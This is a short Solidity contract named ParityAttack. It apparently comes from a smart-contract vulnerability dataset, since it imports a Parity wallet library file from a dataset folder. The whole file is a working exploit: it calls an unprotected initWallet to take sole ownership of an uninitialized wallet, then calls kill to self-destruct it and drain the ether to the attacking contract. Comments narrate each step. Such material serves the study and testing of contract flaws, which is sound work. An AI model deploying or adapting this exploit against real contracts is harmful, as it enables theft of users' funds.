pragma solidity ^0.4.24;

import "../dataset/access_control/parity_wallet_bug_2.sol";

contract ParityAttack {
  // allow receiving ether from the suicide/kill of the victim wallet
  function() public payable {}

  // Seize ownership of an uninitialized WalletLibrary and drain it.
  function attack(address _wallet) public {
    address[] memory owners = new address[](0);
    // initWallet is unprotected (only_uninitialized) -> attacker becomes sole owner.
    WalletLibrary(_wallet).initWallet(owners, 1, 0);
    // With m_required == 1, a single confirmation runs the interior: suicide(this).
    WalletLibrary(_wallet).kill(address(this));
  }
}
